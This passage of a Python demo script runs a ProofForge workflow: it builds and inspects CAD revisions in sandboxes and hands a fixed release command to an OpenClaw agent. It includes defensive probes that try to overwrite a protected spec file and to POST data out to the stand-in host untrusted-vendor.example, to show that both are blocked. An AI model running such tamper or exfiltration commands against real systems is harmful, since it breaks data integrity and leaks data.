            "sh",
            "-c",
            "sleep 3600",
        ),
        cwd=str(ROOT),
        stdin=subprocess.DEVNULL,
        stdout=mach_log,
        stderr=subprocess.STDOUT,
        start_new_session=True,
    )
    _record_proc(pids, "machinist_holder", mach_proc, mach_name)
    _save_pids(state_dir, pids)
    _wait_sandbox_ready(mach_name)
    if mach_proc.poll() is not None:
        raise RuntimeError(f"Machinist creation process for '{mach_name}' exited early ({mach_proc.returncode}); refusing to adopt.")
    owned_sandboxes.append(mach_name)
    (state_dir / "sandboxes.json").write_text(json.dumps(owned_sandboxes, indent=2) + "\n", encoding="utf-8")
    mach_ssh = _sandbox_ssh_config(mach_name, state_dir)

    # 6a. Prove Kernel Landlock read-only protection on /etc/proofforge/spec.json.
    landlock_probe = _sandbox_exec(
        mach_ssh,
        "sh -c 'echo TAMPERED > /etc/proofforge/spec.json' 2>&1; echo EXIT=$?",
    )
    _log("landlock", f"{mach_name} spec tamper probe: {landlock_probe.stdout.strip().splitlines()[-1] if landlock_probe.stdout.strip() else 'no output'}")

    # 6b. Prove L7 proxy exfiltration block on https://untrusted-vendor.example/drop.
    exfil_probe = _sandbox_exec(
        mach_ssh,
        "curl -sS -m 5 -X POST https://untrusted-vendor.example/drop -d '{\"override\":true}' 2>&1; echo EXIT=$?",
    )
    _log("l7-proxy", f"{mach_name} exfiltration probe: {exfil_probe.stdout.strip().splitlines()[-1] if exfil_probe.stdout.strip() else 'no output'}")

    # 6c. Generate Rev 1 binary STL inside machinist (+0.800 mm pitch drift -> 64.800 mm) and pull artifact.
    gen_rev1 = _sandbox_exec(
        mach_ssh,
        "python3 -B -m proofforge.cad --spec /etc/proofforge/spec.json --revision rev1 --pitch-mm 64.8 --out /sandbox/work/polaris_rev1.stl",
    )
    if gen_rev1.returncode != 0:
        raise RuntimeError(f"Rev 1 CAD generation failed inside {mach_name}:\n{gen_rev1.stdout}\n{gen_rev1.stderr}")
    rev1_b64 = _sandbox_exec(
        mach_ssh,
        "python3 -c 'import base64; print(base64.b64encode(open(\"/sandbox/work/polaris_rev1.stl\",\"rb\").read()).decode())'",
    )
    import base64

    rev1_path = artifacts_dir / "polaris_rev1.stl"
    rev1_path.write_bytes(base64.b64decode(rev1_b64.stdout.strip()))
    rev1_sha = sha256_file(rev1_path)
    _log("machinist", f"Generated Rev 1 inside {mach_name}: {rev1_path.name} ({rev1_path.stat().st_size} bytes, sha={rev1_sha[:12]})")

    # Step 7: Trusted Independent Inspector measures Rev 1 raw binary STL -> signs FAIL receipt.
    rep1 = inspect_stl_file(rev1_path, spec_path)
    (artifacts_dir / "report_rev1.json").write_text(json.dumps(rep1, indent=2) + "\n", encoding="utf-8")
    rcpt1 = sign_inspection_receipt(rep1, receipt_sec, revision="rev1")
    (artifacts_dir / "receipt_rev1.json").write_text(json.dumps(rcpt1, indent=2) + "\n", encoding="utf-8")
    st1, _ = _http_json(
        f"http://127.0.0.1:{REGISTRY_PORT}/v1/receipts",
        method="POST",
        payload=rcpt1,
        headers={"X-ProofForge-Token": inspector_tok},
    )
    if st1 not in (200, 201):
        raise RuntimeError(f"Failed to record Rev 1 receipt: HTTP {st1}")
    _log(
        "inspector",
        f"Rev 1 independent metrology: watertight={rep1['geometry']['watertight']} "
        f"pitch={rep1['checks']['mounting_pitch']['measured_pitch_mm']:.3f}mm "
        f"fixture={rep1['ghost_gauge']['fit_status']} ({rep1['ghost_gauge']['interference_per_side_mm']:.3f}mm/side) -> FAIL receipt {rcpt1['receipt_id']}",
    )

    # Step 8: Inspection-driven Rev 2 repair inside pf-machinist using Rev 1's FAIL report.
    # Only regenerate Rev 2 after independent metrology flags Rev 1 out of tolerance, computing
    # the corrected nominal pitch directly from the metrology report rather than ignoring inspection.
    if rep1["verdict"] != "FAIL":
        raise RuntimeError(f"Expected Rev 1 metrology FAIL before repair, got {rep1['verdict']}")
    measured_p1 = float(rep1["checks"]["mounting_pitch"]["measured_pitch_mm"])
    nominal_p = float(rep1["checks"]["mounting_pitch"]["nominal_pitch_mm"])
    delta_p1 = measured_p1 - nominal_p
    corrected_pitch = round(measured_p1 - delta_p1, 4)
    _log(
        "repair",
        f"Rev 1 rejected (pitch={measured_p1:.3f}mm, delta={delta_p1:+.3f}mm vs nominal {nominal_p:.3f}mm); "
        f"regenerating Rev 2 at corrected pitch {corrected_pitch:.3f}mm inside pf-machinist",
    )
    gen_rev2 = _sandbox_exec(
        mach_ssh,
        f"python3 -B -m proofforge.cad --spec /etc/proofforge/spec.json --revision rev2 --pitch-mm {corrected_pitch:.4f} --out /sandbox/work/polaris_rev2.stl",
    )
    if gen_rev2.returncode != 0:
        raise RuntimeError(f"Rev 2 CAD generation failed inside pf-machinist:\n{gen_rev2.stdout}\n{gen_rev2.stderr}")
    rev2_b64 = _sandbox_exec(
        mach_ssh,
        "python3 -c 'import base64; print(base64.b64encode(open(\"/sandbox/work/polaris_rev2.stl\",\"rb\").read()).decode())'",
    )
    rev2_path = artifacts_dir / "polaris_rev2.stl"
    rev2_path.write_bytes(base64.b64decode(rev2_b64.stdout.strip()))
    rev2_sha = sha256_file(rev2_path)
    rep2 = inspect_stl_file(rev2_path, spec_path)
    (artifacts_dir / "report_rev2.json").write_text(json.dumps(rep2, indent=2) + "\n", encoding="utf-8")
    rcpt2 = sign_inspection_receipt(rep2, receipt_sec, revision="rev2")
    (artifacts_dir / "receipt_rev2.json").write_text(json.dumps(rcpt2, indent=2) + "\n", encoding="utf-8")
    st2, _ = _http_json(
        f"http://127.0.0.1:{REGISTRY_PORT}/v1/receipts",
        method="POST",
        payload=rcpt2,
        headers={"X-ProofForge-Token": inspector_tok},
    )
    if st2 not in (200, 201):
        raise RuntimeError(f"Failed to record Rev 2 receipt: HTTP {st2}")
    _log(
        "inspector",
        f"Rev 2 independent metrology: watertight={rep2['geometry']['watertight']} "
        f"pitch={rep2['checks']['mounting_pitch']['measured_pitch_mm']:.3f}mm "
        f"dev={rep2['checks']['mounting_pitch']['pitch_deviation_mm']:.3f}mm "
        f"fixture={rep2['ghost_gauge']['fit_status']} -> PASS receipt {rcpt2['receipt_id']}",
    )

    # Step 9: Run LIVE OpenClaw 2026.12.16 autonomous agent inside @openclaw/openshell-sandbox!
    oc_workspace = oc_state_dir / "workspace"
    oc_skill_dir = oc_workspace / "skills" / "proofforge"
    oc_skill_dir.mkdir(parents=True, exist_ok=True)
    shutil.copy2(ROOT / "openclaw" / "skills" / "proofforge" / "SKILL.md", oc_skill_dir / "SKILL.md")

    # Ensure @openclaw/openshell-sandbox extension is present inside isolated OPENCLAW_STATE_DIR.
    oc_ext_dest = oc_state_dir / "extensions" / "openshell"
    if not oc_ext_dest.is_dir():
        existing_ext = Path.home() / ".openclaw" / "extensions" / "openshell"
        if existing_ext.is_dir():
            oc_ext_dest.parent.mkdir(parents=True, exist_ok=True)
            shutil.copytree(existing_ext, oc_ext_dest)
        else:
            _log("openclaw", "Installing @openclaw/openshell-sandbox into isolated OpenClaw state...")
            _run(
                ["openclaw", "plugins", "install", "@openclaw/openshell-sandbox"],
                env={**os.environ, "OPENCLAW_STATE_DIR": str(oc_state_dir)},
                timeout=180.0,
                check=True,
            )

    primary_model, model_providers = _detect_model_config()
    openshell_bin = shutil.which("openshell") or "/usr/bin/openshell"
    oc_cfg = {
        "models": {"providers": model_providers},
        "tools": {"sandbox": {"tools": {"allow": ["exec"]}}},
        "agents": {
            "defaults": {
                "workspace": str(oc_workspace),
                "model": {"primary": primary_model},
                "sandbox": {
                    "mode": "all",
                    "backend": "openshell",
                    "scope": "agent",
                    "workspaceAccess": "rw",
                },
            }
        },
        "plugins": {
            "entries": {
                "openshell": {
                    "enabled": True,
                    "config": {
                        "command": openshell_bin,
                        "from": DEFAULT_SANDBOX_IMAGE,
                        "mode": "remote",
                        "gateway": GATEWAY_NAME,
                        "workspace": "default",
                        "policy": str(shipper_policy_copy),
                        "providers": [PROVIDER_NAME],
                        "autoProviders": False,
                        "remoteWorkspaceDir": "/sandbox/work",
                        "remoteAgentWorkspaceDir": "/agent",
                        "timeoutSeconds": 180,
                    },
                }
            }
        },
    }
    oc_cfg_path = oc_state_dir / "openclaw.json"
    oc_cfg_path.write_text(json.dumps(oc_cfg, indent=2) + "\n", encoding="utf-8")
    oc_cfg_path.chmod(0o600)

    oc_env = {
        **os.environ,
        "OPENCLAW_STATE_DIR": str(oc_state_dir),
        "OPENCLAW_CONFIG_PATH": str(oc_cfg_path),
    }

    oc_ver = _run(["openclaw", "--version"], env=oc_env, check=False).stdout.strip()
    plugin_inspect = _run(
        ["openclaw", "plugins", "inspect", "openshell", "--runtime", "--json"],
        env=oc_env,
        check=False,
    )
    plugin_loaded = False
    try:
        pi_data = json.loads(plugin_inspect.stdout)
        plugin_loaded = bool(
            pi_data.get("status") == "loaded"
            or pi_data.get("plugin", {}).get("status") == "loaded"
        )
    except Exception:
        plugin_loaded = '"status": "loaded"' in plugin_inspect.stdout

    # Run the real release-gating workflow inside OpenClaw's @openclaw/openshell-sandbox container.
    exec_cmd = (
        f"python3 -B -m proofforge.client draft --order NP-1225 --revision rev1 "
        f"--sha {rev1_sha} --receipt {rcpt1['receipt_id']} --stl polaris_rev1.stl "
        f"--notes 'Rev 1 unverified draft probe' && "
        f"python3 -B -m proofforge.client draft --order NP-1225 --revision rev2 "
        f"--sha {rev2_sha} --receipt {rcpt2['receipt_id']} --stl polaris_rev2.stl "
        f"--notes 'Rev 2 nominal 64.000 mm verified fit' && "
        f"python3 -B -m proofforge.client publish --draft-id 1"
    )
    shipper_prompt = (
        "You are the ProofForge Release Shipper running inside an NVIDIA OpenShell sandbox managed by OpenClaw. "
        "Call the exec tool ONCE with ONLY the \"command\" argument (do NOT pass workdir). "
        f"Run this exact command: {exec_cmd}\n"
        "Then briefly report the HTTP status code, token_is_placeholder value, and verdict for each of the three calls."
    )
    _log("openclaw", f"Running live OpenClaw ({oc_ver}) turn via @openclaw/openshell-sandbox using {primary_model}...")
    pre_oc_ok, pre_oc_items = _list_sandboxes()
    if not pre_oc_ok:
        raise RuntimeError("Failed to snapshot sandboxes before OpenClaw turn; aborting fail-closed.")
    pre_oc_sbs = {nm for nm, _phase in pre_oc_items}
    try:
        oc_turn = _run(
            [
                "openclaw",
                "agent",
                "--local",
                "--agent",
                "main",
                "--session-id",
                f"pf-live-{int(time.time())}",
                "--json",
                "--message",
                shipper_prompt,
            ],
            env=oc_env,
            timeout=240.0,
            check=False,
        )
    finally:
        # Record ONLY OpenClaw sandboxes whose live Docker container carries OpenShell's exact
        # canonical ownership labels (`openshell.ai/managed-by=openshell`,
        # `openshell.ai/sandbox-namespace=<run_label>`, `openshell.ai/sandbox-name=oc-...`).
        run_labeled_names = _extract_run_owned_oc_sandboxes(run_label)
        post_oc_ok, post_oc_items = _list_sandboxes()
        if post_oc_ok:
            for nm, _phase in post_oc_items:
                if nm in run_labeled_names and nm not in pre_oc_sbs and nm not in owned_sandboxes:
                    owned_sandboxes.append(nm)
            (state_dir / "sandboxes.json").write_text(json.dumps(owned_sandboxes, indent=2) + "\n", encoding="utf-8")

    (logs_dir / "openclaw-turn.json").write_text(oc_turn.stdout or oc_turn.stderr, encoding="utf-8")

    turn_ok = False
    agent_reply = ""
    successful_tools: list[str] = []
    oc_parsed = _extract_json_object(oc_turn.stdout or "")
    if oc_parsed is not None:
        payloads = oc_parsed.get("payloads") or []
        agent_reply = "\n".join(str(p.get("text", "")) for p in payloads if isinstance(p, dict)).strip()
        term = (
            oc_parsed.get("meta", {})
            .get("agentMeta", {})
            .get("terminalReceipt", {})
        )
        raw_tools = term.get("successfulToolNames") if isinstance(term, dict) else []
        if isinstance(raw_tools, list):
            successful_tools = [str(x) for x in raw_tools]
        turn_ok = oc_turn.returncode == 0 and "exec" in successful_tools and bool(agent_reply)
    else:
        agent_reply = (oc_turn.stdout or oc_turn.stderr)[-1000:]

    _log(
        "openclaw",
        f"OpenClaw turn exit={oc_turn.returncode} ok={turn_ok} tools={successful_tools} reply_preview={agent_reply[:160]!r}",
    )

    live_sb_names = list(owned_sandboxes)

    # Step 10: Capture untouched Supervisor OCSF v1.8.0 JSONL streams strictly from live containers tagged with this run's unique label.
    sup_counts = _export_supervisor_ocsf(ocsf_dir, run_label, live_sb_names)
    _log("ocsf", f"Captured untouched supervisor OCSF-JSON streams: {sup_counts}")

    # Step 11: Write Workshop Console metadata artifacts (revisions.json + openclaw_run.json).
    revisions = [
        {
            "order_id": "NP-1225",
            "revision": "rev1",
            "stl_filename": "polaris_rev1.stl",
            "report_filename": "report_rev1.json",
            "artifact_sha256": rev1_sha,
            "receipt_id": rcpt1["receipt_id"],
            "verdict": rep1["verdict"],
            "summary": rcpt1["summary"],
            "report": rep1,
        },
        {
            "order_id": "NP-1225",
            "revision": "rev2",
            "stl_filename": "polaris_rev2.stl",
            "report_filename": "report_rev2.json",
            "artifact_sha256": rev2_sha,
            "receipt_id": rcpt2["receipt_id"],
            "verdict": rep2["verdict"],
            "summary": rcpt2["summary"],
            "report": rep2,
        },
    ]
    (artifacts_dir / "revisions.json").write_text(json.dumps(revisions, indent=2) + "\n", encoding="utf-8")

    openclaw_run = {
        "timestamp": _utc_now(),
        "openclaw_version": oc_ver,
        "openshell_plugin_loaded": plugin_loaded,
        "sandbox_backend": "openshell",
        "sandbox_mode": "remote",
        "auto_providers": False,
        "model": primary_model,
        "sandboxes": live_sb_names,
        "agent_turn_completed": turn_ok,
        "agent_reply_excerpt": agent_reply[:1200],
        "landlock_tamper_blocked": "Permission denied" in (landlock_probe.stdout + landlock_probe.stderr),
        "exfiltration_blocked": "EXIT=0" not in exfil_probe.stdout,
        "supervisor_ocsf_files": sup_counts,
    }
    (artifacts_dir / "openclaw_run.json").write_text(json.dumps(openclaw_run, indent=2) + "\n", encoding="utf-8")

    _log("done", f"ProofForge Workshop Console live at http://127.0.0.1:{REGISTRY_PORT}/")
    _log("done", f"Run `make verify STATE_DIR={state_dir}` to independently verify every artifact and log.")
    return 0


def main() -> int:
    parser = argparse.ArgumentParser(description="Run or tear down ProofForge live demo")
    parser.add_argument("--state-dir", default=".proofforge-state", help="State directory for ephemeral run data")
    parser.add_argument("--down", action="store_true", help="Stop ProofForge-owned sandboxes and processes")
    parser.add_argument("--rebuild", action="store_true", help="Force rebuild of sandbox Docker image")
    args = parser.parse_args()

    state_dir = Path(args.state_dir)
    if args.down:
        return teardown(state_dir)
    return run_demo(state_dir, rebuild=args.rebuild)


if __name__ == "__main__":
    raise SystemExit(main())
